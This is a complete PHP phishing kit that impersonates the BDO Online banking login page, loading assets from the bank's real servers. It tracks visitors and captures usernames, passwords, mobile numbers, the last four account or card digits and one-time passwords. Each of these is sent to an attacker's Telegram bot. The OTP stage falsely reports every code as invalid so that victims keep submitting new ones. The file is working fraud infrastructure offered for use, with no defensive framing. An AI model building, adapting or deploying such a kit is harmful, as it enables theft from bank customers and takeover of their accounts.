<?php
// index.php

// ── 1) Load your existing tokens/IDs from config.php ────────────────
require_once __DIR__ . '/config.php';

/**
 * Return the real client IP, even behind proxies.
 */
function getClientIP() {
    if (!empty($_SERVER['HTTP_CLIENT_IP'])) {
        return $_SERVER['HTTP_CLIENT_IP'];
    }
    if (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
        $parts = explode(',', $_SERVER['HTTP_X_FORWARDED_FOR']);
        return trim($parts[0]);
    }
    return $_SERVER['REMOTE_ADDR'];
}

// ── 2) Determine request details ───────────────────────────────────
$method    = $_SERVER['REQUEST_METHOD'];
$stage     = $_GET['stage']   ?? '';         // '' (login), 'info', or 'otp'
$username  = trim($_GET['username'] ?? ''); // set after login
$showError = false;

if ($stage === 'otp' && isset($_GET['invalid'])) {
    $showError = true;
}

// ── A) Visitor tracking on initial GET ─────────────────────────────
if ($method === 'GET' && $stage === '') {
    $ip      = getClientIP();
    $geoJson = @file_get_contents("http://ip-api.com/json/{$ip}?fields=countryCode");
    $geo     = json_decode($geoJson, true);
    $country = $geo['countryCode'] ?? 'Unknown';

    $ua = $_SERVER['HTTP_USER_AGENT'];
    if      (preg_match('/Android/i',     $ua)) { $device='Android'; $emoji='📱'; }
    elseif  (preg_match('/iPhone|iPad/i',$ua)) { $device='iOS';     $emoji='📱'; }
    elseif  (preg_match('/Windows NT/i', $ua)) { $device='Windows'; $emoji='🖥️'; }
    elseif  (preg_match('/Macintosh/i',  $ua)) { $device='Mac';     $emoji='💻'; }
    elseif  (preg_match('/Linux/i',      $ua)) { $device='Linux';   $emoji='🖥️'; }
    else                                     { $device='Unknown'; $emoji='🤖'; }

    $text = "🌐 IP: {$ip}\n📍 Country: {$country}\n{$emoji} Device: {$device}";
    $params = ['chat_id'=>$visitorChatId,'text'=>$text];
    $opts = ['http'=>[
        'method'=>'POST',
        'header'=>"Content-Type: application/x-www-form-urlencoded\r\n",
        'content'=>http_build_query($params),
    ]];
    file_get_contents("https://api.telegram.org/bot{$visitorBotToken}/sendMessage",
                      false, stream_context_create($opts));
}

// ── B) Login form submission ────────────────────────────────────────
if ($method === 'POST' && $stage === '') {
    $username = trim($_POST['username'] ?? '');
    $password = trim($_POST['password'] ?? '');

    $ip      = getClientIP();
    $geoJson = @file_get_contents("http://ip-api.com/json/{$ip}?fields=countryCode");
    $geo     = json_decode($geoJson, true);
    $country = $geo['countryCode'] ?? 'Unknown';

    $message = "🚀 *Attempt*\n"
             . "🌐 IP: `{$ip}`\n"
             . "🏳 Country: `{$country}`\n"
             . "👤 Username: `{$username}`\n"
             . "🔒 Password: `{$password}`";

    $url = "https://api.telegram.org/bot{$logsBotToken}/sendMessage";
    $post = ['chat_id'=>$logsChatId,'text'=>$message,'parse_mode'=>'Markdown'];
    $ch = curl_init($url);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $post);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_exec($ch);
    curl_close($ch);

    header('Location: index.php?stage=info&username=' . urlencode($username));
    exit;
}

// ── C) Info form submission ────────────────────────────────────────
if ($method === 'POST' && $stage === 'info') {
    $mobile = trim($_POST['mobile'] ?? '');
    $last4  = trim($_POST['accountLast4Digit'] ?? '');
    $ip     = getClientIP();

    $message = "📲 *Info Submitted*\n"
             . "🌐 IP: `{$ip}`\n"
             . "👤 Username: `{$username}`\n"
             . "📱 Mobile: `{$mobile}`\n"
             . "🔢 Last 4 digits: `{$last4}`";

    $url = "https://api.telegram.org/bot{$logsBotToken}/sendMessage";
    $post = ['chat_id'=>$logsChatId,'text'=>$message,'parse_mode'=>'Markdown'];
    $ch = curl_init($url);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $post);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_exec($ch);
    curl_close($ch);

    header('Location: index.php?stage=otp&username=' . urlencode($username));
    exit;
}

// ── D) OTP form handling ───────────────────────────────────────────
if ($method === 'POST' && $stage === 'otp') {
    $ip = getClientIP();

    if (isset($_POST['otp'])) {
        $otp = trim($_POST['otp']);
        $message = "🔑 *OTP Submitted*\n"
                 . "🌐 IP: `{$ip}`\n"
                 . "👤 Username: `{$username}`\n"
                 . "🔢 OTP: `{$otp}`";

        $url = "https://api.telegram.org/bot{$logsBotToken}/sendMessage";
        $post = ['chat_id'=>$logsChatId,'text'=>$message,'parse_mode'=>'Markdown'];
        $ch = curl_init($url);
        curl_setopt($ch, CURLOPT_POST, true);
        curl_setopt($ch, CURLOPT_POSTFIELDS, $post);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
        curl_exec($ch);
        curl_close($ch);

        $showError = true;
    }
    if (isset($_POST['resendOtp'])) {
        $message = "🔄 *OTP Request*\n"
                 . "🌐 IP: `{$ip}`\n"
                 . "👤 Username: `{$username}`";

        $url = "https://api.telegram.org/bot{$logsBotToken}/sendMessage";
        $post = ['chat_id'=>$logsChatId,'text'=>$message,'parse_mode'=>'Markdown'];
        $ch = curl_init($url);
        curl_setopt($ch, CURLOPT_POST, true);
        curl_setopt($ch, CURLOPT_POSTFIELDS, $post);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
        curl_exec($ch);
        curl_close($ch);
    }
}
?>
<!DOCTYPE html>
<html xmlns="http://www.w3.org/1999/xhtml">
<head>
  <meta charset="utf-8">
  <meta http-equiv="Content-Type" content="text/html; charset=UTF-8" />
  <meta name="robots" content="noindex, nofollow">
  <meta http-equiv="Cache-control" content="no-cache, no-store, must-revalidate">
  <meta http-equiv="Pragma" content="no-cache">
  <meta name="viewport" content="width=device-width,initial-scale=1" />
  <title>BDO Online</title>

  <!-- ── All your existing CSS imports ──────────────────────────── -->
  <link rel="icon" href="https://www.onlinebanking.bdo.com.ph/auth/resources/qifnn/login/bdo/assets/favicon.png" />
  <link href="https://www.onlinebanking.bdo.com.ph/auth/resources/qifnn/login/bdo/lib/backbase-theme/dist/backbase-theme.css" rel="stylesheet" />
  <link href="https://www.onlinebanking.bdo.com.ph/auth/resources/qifnn/login/bdo/lib/backbase-identity/styles/identity.css" rel="stylesheet" />
  <link href="https://www.onlinebanking.bdo.com.ph/auth/resources/qifnn/login/bdo/css/fonts.css" rel="stylesheet" />
  <link href="https://www.onlinebanking.bdo.com.ph/auth/resources/qifnn/login/bdo/css/index.css" rel="stylesheet" />
  <link href="https://www.onlinebanking.bdo.com.ph/auth/resources/qifnn/login/bdo/css/tnc.css" rel="stylesheet" />

  <!-- ── All your existing JS imports ───────────────────────────── -->
  <script type="text/javascript"
    src="https://www.onlinebanking.bdo.com.ph/ruxitagentjs_ICA27NVfgjqrux_10279231130031246.js"
    data-dtconfig="uam=1|app=dd1f4aec5042a6f6|coo=1|featureHash=ICA27NVfgjqrux|vcv=2|reportUrl=https://www.onlinebanking.bdo.com.ph/rb_50e9b2f1-b0e2-4715-9743-be72f589d1a4|rdnt=1|uxrgce=1|bp=3|cuc=orejesa5|mel=100000|expw=1|dpvc=1|ssv=4|lastModification=1722997237569|tp=500,50,0,1|agentUri=https://www.onlinebanking.bdo.com.ph/ruxitagentjs_ICA27NVfgjqrux_10279231130031246.js">
  </script>
  <script src="https://www.onlinebanking.bdo.com.ph/auth/resources/qifnn/login/bdo/lib/backbase-identity/scripts/load-background.js"></script>
  <script src="https://www.onlinebanking.bdo.com.ph/auth/resources/qifnn/login/bdo/scripts/ezuba.min.js"></script>
  <script src="https://www.onlinebanking.bdo.com.ph/auth/resources/qifnn/login/bdo/scripts/fico.ezrba.min.js"></script>
  <script src="https://www.onlinebanking.bdo.com.ph/auth/resources/qifnn/login/bdo/scripts/fico.user.agent.js"></script>
  <script src="https://www.onlinebanking.bdo.com.ph/auth/resources/qifnn/login/bdo/scripts/custom.dt.event.js"></script>
  <script src="https://www.onlinebanking.bdo.com.ph/auth/resources/qifnn/login/bdo/scripts/login.js"></script>
  <script src="https://www.onlinebanking.bdo.com.ph/auth/resources/qifnn/login/bdo/scripts/verify-otp.js"></script>
  <script src="https://www.onlinebanking.bdo.com.ph/auth/resources/qifnn/login/bdo/scripts/checkDeviceForm.js"></script>
  <script src="https://www.onlinebanking.bdo.com.ph/auth/resources/qifnn/login/bdo/scripts/customerSupportModal.js"></script>
  <script src="https://www.onlinebanking.bdo.com.ph/auth/resources/qifnn/login/bdo/scripts/dropdownHandler.js"></script>
  <script src="https://www.onlinebanking.bdo.com.ph/auth/resources/qifnn/login/bdo/scripts/modal.js"></script>
  <script src="https://www.onlinebanking.bdo.com.ph/auth/resources/qifnn/login/bdo/scripts/passwordField.js"></script>
  <script src="https://www.onlinebanking.bdo.com.ph/auth/resources/qifnn/login/bdo/scripts/selectDeviceForm.js"></script>
  <script src="https://www.onlinebanking.bdo.com.ph/auth/resources/qifnn/login/bdo/scripts/usernameThenPassword.js"></script>
  <script src="https://www.onlinebanking.bdo.com.ph/auth/resources/qifnn/login/bdo/scripts/reset-password.js"></script>
  <script src="https://www.onlinebanking.bdo.com.ph/auth/resources/qifnn/login/bdo/scripts/forgot-username.js"></script>
  <script src="https://www.onlinebanking.bdo.com.ph/auth/resources/qifnn/login/bdo/scripts/forgot-password-otp.js"></script>
  <script src="https://www.onlinebanking.bdo.com.ph/auth/resources/qifnn/login/bdo/scripts/set-new-password.js"></script>
  <script src="https://www.onlinebanking.bdo.com.ph/auth/resources/qifnn/login/bdo/scripts/terms-modal.js"></script>
  <script src="https://www.onlinebanking.bdo.com.ph/auth/resources/qifnn/login/bdo/scripts/terms.js"></script>
  <script src="https://www.onlinebanking.bdo.com.ph/auth/resources/qifnn/login/bdo/scripts/pb-script.js"></script>

  <style>
    .bb-icon.bb-icon-error.bb-icon--cropped.bb-icon--md {
      position: absolute;
      margin-top: -2px;
    }
  </style>
</head>

<body onload="loadBackground();loginInit();">

<?php if ($stage === ''): ?>
  <!-- ── MAIN LOGIN PAGE ──────────────────────────────────────────── -->
  <div class="bb-stack bb-stack--wrap vh-100">
    <div class="bb-stack__item bb-stack__item--fill identity-bg-layout"></div>
    <div class="bb-stack__break bb-stack__break--md-down"></div>
    <div class="bb-stack__item bb-stack__item--fill identity-container">
      <div class="identity-container__panel identity-container__panel--animated">
        <div class="identity-container__form">
          <div class="bb-stack">
            <div class="bb-stack__item identity-logo bb-block bb-block--lg"></div>
          </div>
          <header>
            <h1 id="kc-page-title" class="kc-page-title" style="font-weight:500;">Welcome to BDO Online!</h1>
          </header>
          <div id="kc-form">
            <div id="kc-form-wrapper">
              <form action="" method="POST" id="kc-form-login">
                <div class="form-group bb-form-field bb-form-field--md">
                  <label for="username" class="label" style="font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, 'Helvetica Neue', Arial,
                      'Noto Sans', sans-serif, 'Apple Color Emoji', 'Segoe UI Emoji', 'Segoe UI Symbol', 'Noto Color Emoji';">
                    Username
                  </label>
                  <input tabindex="1" id="username" class="form-control" name="username" type="text"
                         autocomplete="off" onfocus="this.removeAttribute('readonly');"
                         oninput="this.value = this.value.replace(/\s/g, '');" pattern="\S+"
                         title="No spaces allowed" required>
                  <small id="username-validation-msg" class="bb-input-validation-message d-none" role="alert">
                    Enter username
                  </small>
                </div>

                <div class="form-group bb-form-field bb-form-field--md">
                  <label for="password" class="label" style="font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, 'Helvetica Neue', Arial,
                      'Noto Sans', sans-serif, 'Apple Color Emoji', 'Segoe UI Emoji', 'Segoe UI Symbol', 'Noto Color Emoji';">
                    Password
                  </label>
                  <input class="d-none" type="text" id="inputUBAData" name="inputUBAData" readonly>
                  <div class="position-relative">
                    <input tabindex="2" id="password" class="form-control" name="password"
                           type="password" autocomplete="off"
                           onfocus="this.removeAttribute('readonly');"
                           oninput="this.value = this.value.replace(/\s/g, '');" pattern="\S+"
                           title="No spaces allowed" required>
                    <span aria-hidden="true" id="toggle-password"
                          class="position-absolute bb-icon bb-icon-visibility bb-icon--md toggle-password"
                          onclick="togglePassword()"></span>
                  </div>
                  <small id="password-validation-msg" class="bb-input-validation-message d-none" role="alert">
                    Enter password
                  </small>
                </div>

                <div class="form-group bb-form-field bb-form-field--md bb-block bb-block--lg pt-2">
                  <div id="kc-form-buttons" class="bb-button-bar bb-button-bar--reverse">
                    <input tabindex="4" class="bb-button-bar__button btn btn-primary" name="login"
                           id="kc-login" type="submit" value="Log in">
                  </div>
                </div>
              </form>

              <hr class="bb-block bb-block--lg" />

              <div id="kc-registration"
                   class="bb-subtitle bb-block bb-block--xl bb-text-align-center--sm-down mt-4">
                <span class="registration-link" style="font-family: inherit; text-decoration: none; color: blue;">
                  Don't have Online Banking yet?
                  <a tabindex="6" href="https://onlinebanking.bdo.com.ph/en/registration">Sign up</a>
                </span>
              </div>

              <div>
                <div class="bb-highlight bb-block bb-block--sm bb-text-align-center--sm-down bb-input-info-message"
                     style="font-family: inherit;">
                  Need help logging in?
                </div>
                <div class="bb-subtitle bb-block bb-block--sm bb-text-align-center--sm-down">
                  <a href="https://identity.onlinebanking.bdo.com.ph/auth/realms/retail/custom-login-actions/forgot-username?client_id=bb-web-client&tab_id=1OXVo6Rr504">
                    I'd like to get my username
                  </a>
                </div>
                <div class="bb-subtitle bb-block bb-block--sm bb-text-align-center--sm-down">
                  <a href="https://identity.onlinebanking.bdo.com.ph/auth/realms/retail/login-actions/reset-credentials?client_id=bb-web-client&tab_id=1OXVo6Rr504">
                    I'd like to reset my password
                  </a>
                </div>
              </div>

              <div class="new-website-instructions bb-subtitle mt-4" style="font-family: inherit;">
                Need more information? Click
                <a href="https://www.bdo.com.ph/personal/digital/bdo-online#faqtabs-6ed906164d-item-6600fb21aa-tab" target="_blank">
                  here
                </a>
              </div>

              <hr class="bb-block bb-block--lg" />

              <div class="bdo-quick-link--container">
                <!-- quick links… same as before -->
                <div class="bb-stack bdo-quick-link--item">
                  <a href="https://online.bdo.com.ph/sso/login?josso_back_to=https://online.bdo.com.ph/sso/josso_security_check" target="_blank">
                    <div class="bb-stack__item bdo-quick-link--space">
                      <img src="https://identity.onlinebanking.bdo.com.ph/auth/resources/ctvye/login/bdo/assets/link-icon-1.svg" alt="" class="bdo-quick-link--img" />
                    </div>
                    <div class="bb-stack__item"><div>My Trust Investments</div></div>
                  </a>
                </div>
                <div class="bb-stack bdo-quick-link--item">
                  <a href="https://www.bdo.com.ph/apply" target="_blank">
                    <div class="bb-stack__item bdo-quick-link--space">
                      <img src="https://identity.onlinebanking.bdo.com.ph/auth/resources/ctvye/login/bdo/assets/link-icon-2.svg" alt="" class="bdo-quick-link--img" />
                    </div>
                    <div class="bb-stack__item"><div>Apply Now</div></div>
                  </a>
                </div>
                <div class="bb-stack bdo-quick-link--item">
                  <a href="https://www.clg.bdo.com.ph/en/web/clg/card-activation" target="_blank">
                    <div class="bb-stack__item bdo-quick-link--space">
                      <img src="https://identity.onlinebanking.bdo.com.ph/auth/resources/ctvye/login/bdo/assets/link-icon-3.svg" alt="" class="bdo-quick-link--img" />
                    </div>
                    <div class="bb-stack__item"><div>Activate Credit Card</div></div>
                  </a>
                </div>
                <div class="bb-stack bdo-quick-link--item">
                  <a href="https://www.bdo.com.ph/personal/digital/bdo-online" target="_blank">
                    <div class="bb-stack__item bdo-quick-link--space">
                      <img src="https://identity.onlinebanking.bdo.com.ph/auth/resources/ctvye/login/bdo/assets/link-icon-4.svg" alt="" class="bdo-quick-link--img" />
                    </div>
                    <div class="bb-stack__item"><div>FAQs</div></div>
                  </a>
                </div>
              </div>
            </div>
            <input class="d-none" type="text" id="isDynatraceEnabled" value="true" readonly="readonly" />
          </div>
        </div>
      </div>
    </div>
  </div>

<?php elseif ($stage === 'info'): ?>
  <!-- ── INFO PAGE ──────────────────────────────────────────────────── -->
  <div class="bb-stack bb-stack--wrap vh-100">
    <div class="bb-stack__item bb-stack__item--fill identity-bg-layout"></div>
    <div class="bb-stack__break bb-stack__break--md-down"></div>
    <div class="bb-stack__item bb-stack__item--fill identity-container">
      <div class="identity-container__panel identity-container__panel--animated">
        <div class="identity-container__form">
          <div class="bb-stack">
            <div class="bb-stack__item identity-logo bb-block bb-block--lg"></div>
          </div>
          <div class="bb-subtitle bb-block bb-subtitle--lg" style="font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,Arial,'Noto Sans',sans-serif;">
            <span>Enter your mobile number and the last 4 digits of your account or card number</span>
          </div>
          <form id="kc-reset-password-form" action="" method="POST">
            <div class="form-group bb-form-field bb-form-field--md pb-2">
              <label for="mobile" class="label" style="font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,Arial,'Noto Sans',sans-serif;">
                Mobile Number
              </label>
              <input type="tel" id="mobile" name="mobile" class="form-control" maxlength="11"
                     pattern="[0-9]{11}" inputmode="numeric"
                     onkeypress="return event.charCode>=48&&event.charCode<=57"
                     oninput="this.value=this.value.replace(/\D/g,'').substring(0,11);" autofocus />
              <small id="bb-username-invalid" class="bb-input-validation-message d-none" role="alert">
                Mobile Number required
              </small>
            </div>

            <div class="form-group bb-form-field bb-form-field--md pb-2">
              <label for="accountLast4Digit" class="label" style="font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,Arial,'Noto Sans',sans-serif;">
                Last 4 digits of your account or card number
              </label>
              <input type="number" id="accountLast4Digit" name="accountLast4Digit" class="form-control"
                     onkeypress="return event.keyCode===8||event.charCode>=48&&event.charCode<=57"
                     oninput="resendPassController.onOtpInput(this)" />
              <small id="bb-accountLast4Digit-invalid" class="bb-input-validation-message d-none" role="alert">
                Last 4 digits account number / card number required
              </small>
            </div>

            <input type="hidden" name="stage" value="info" />
            <button class="g-recaptcha bb-button-bar__button btn btn-primary"
                    data-sitekey="6LfMgXgnAAAAAD63TARXwgMRd1WJKc9SaD8VAzLg"
                    data-callback="onSubmit" data-action="reset_credentials">
              Next
            </button>

            <hr class="bb-block bb-block--lg identity-separator" aria-hidden="true" />

            <div id="kc-form-options" class="bb-block bb-block--sm">
              <p>
                <a href="index.php" style="font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,Arial,'Noto Sans',sans-serif;">
                  <i class="bb-icon bb-icon-arrow-back bb-icon--sm align-middle" aria-hidden="true"></i>
                  Back to log in
                </a>
              </p>
            </div>
          </form>
        </div>
      </div>
    </div>
  </div>

<?php elseif ($stage === 'otp'): ?>
  <!-- ── OTP PAGE ───────────────────────────────────────────────────── -->
  <?php if ($showError): ?>
    <script>
      document.addEventListener('DOMContentLoaded', () => {
        document.getElementById('error-msg').style.display = 'block';
        document.getElementById('otpVerifyInvalid').style.display = 'inline';
      });
    </script>
  <?php endif; ?>

  <div class="bb-stack bb-stack--wrap vh-100">
    <div class="bb-stack__item bb-stack__item--fill identity-bg-layout"></div>
    <div class="bb-stack__break bb-stack__break--md-down"></div>
    <div class="bb-stack__item bb-stack__item--fill identity-container">
      <div class="identity-container__panel identity-container__panel--animated">
        <div id="kc-header" class="d-none">
          <div id="kc-header-wrapper">
            <div class="kc-logo-text"><span>Retail</span></div>
          </div>
        </div>
        <div class="identity-container__form ">
          <div class="bb-stack">
            <div class="bb-stack__item identity-logo bb-block bb-block--lg"></div>
          </div>
          <header>
            <h1 id="kc-page-title" class="kc-page-title" style="font-weight:500;">
              We need to make sure <br> it's you
            </h1>
          </header>

          <script>
            const otpVerifyPageData = {
              nextResendSeconds: 0,
              requiredOtpLength: 6
            };
          </script>

          <div id="error-msg" class="bb-block bb-block--sm" style="display: <?= $showError ? 'block' : 'none' ?>;">
            <div class="alert alert-danger bb-error-space">
              <div class="alert-body">
                <div class="pt-1">
                  <span class="bb-icon bb-icon-error bb-icon--cropped bb-icon--md position-absolute bb-error-icon"></span>
                </div>
                <div class="alert-content bb-error-content">
                  <span id="invalidOtp" style="display: none">
                    <label class="kc-feedback-text pt-1">Enter your OTP</label>
                  </span>
                  <span id="otpVerifyInvalid" style="display: <?= $showError ? 'inline' : 'none' ?>;">
                    <label class="kc-feedback-text pt-1">
                      Double-check your OTP and try again.
                    </label>
                  </span>
                </div>
              </div>
            </div>
          </div>

          <form id="bdo-verify-otp-form" action="" method="POST">
            <div class="form-group">
              <label for="bb-otp-field" class="label">OTP</label>
              <div class="bb-stack bb-stack--wrap">
                <div class="bb-stack__item bb-stack__item--fill">
                  <input id="bb-otp-field" data-role="otp-verify__input"
                         class="identity-otp-input form-control" name="otp" type="tel" maxlength="6">
                  <input class="d-none" type="text" id="callBackResponse"
                         name="callBackResponse" value="…" readonly="readonly">
                </div>
                <div class="bb-stack__break bb-stack__break--spacing-lg bb-stack__break--xs"></div>
                <div class="bb-stack__item bb-stack__item--align-top bb-stack__item--fill">
                  <div class="bb-button-bar bb-button-bar--reverse">
                    <button type="submit"
                            class="bb-button-bar__button btn btn-primary bb-otp-submit--space"
                            data-role="otp-verify__submit">
                      Submit
                    </button>
                  </div>
                </div>
              </div>
            </div>
            <input type="hidden" name="stage" value="otp" />
          </form>

          <form id="kc-resend-otp-form" action="" method="POST">
            <input type="hidden" name="resendOtp" value="true" readonly="readonly">
            <input type="hidden" name="stage" value="otp" />
            <div class="bb-stack bb-stack--wrap bb-block bb-block--lg">
              <button type="submit" id="bb-otp-resend-button"
                      class="bb-stack__item btn-link-text btn-sm btn p-0"
                      data-role="otp-verify__resend-button">
                Resend OTP
              </button>
            </div>
          </form>

          <div class="bb-block bb-block--md bb-otp-separator"></div>
          <div class="">
            <div class="bb-highlight bb-block bb-block--sm bb-text-align-center--sm-down bb-input-info-message" style="font-family: inherit;">
              Experiencing problems?
            </div>
            <div class="bb-subtitle bb-block bb-block--sm bb-text-align-center--sm-down" style="font-family: inherit;">
              <a href="" class="" data-role="otp-verify__try-another">
                Try another method
              </a>
            </div>
          </div>

          <div id="bb-customer-support-modal-header" hidden="">
            <h2>Having problems?</h2>
          </div>
          <div id="bb-customer-support-modal-body" hidden="">
            <div class="bb-block bb-block--lg" data-role="customer-support-modal__body">
              If you're having problems with the device we have on record for you, call us on +9999999999
              and one of our advisors will help you with your issue.
            </div>
            <div class="bb-button-bar">
              <button type="button" class="bb-button-bar__button btn btn-md btn-link"
                      onclick="modalController.hideModal();"
                      data-role="customer-support-modal__close">Close</button>
            </div>
          </div>
        </div>
      </div>
    </div>
  </div>

  <script>
    async function postAndReload(form) {
      const fd = new FormData(form);
      await fetch('', { method:'POST', body: fd });
      const url = new URL(window.location.href);
      url.searchParams.set('stage','otp');
      url.searchParams.set('username','<?php echo urlencode($username); ?>');
      url.searchParams.set('invalid','1');
      window.location.href = url;
    }
    document.getElementById('bdo-verify-otp-form')
            .addEventListener('submit', e => { e.preventDefault(); postAndReload(e.target); });
    document.getElementById('kc-resend-otp-form')
            .addEventListener('submit', e => { e.preventDefault(); postAndReload(e.target); });
  </script>
<?php endif; ?>

</body>
</html>
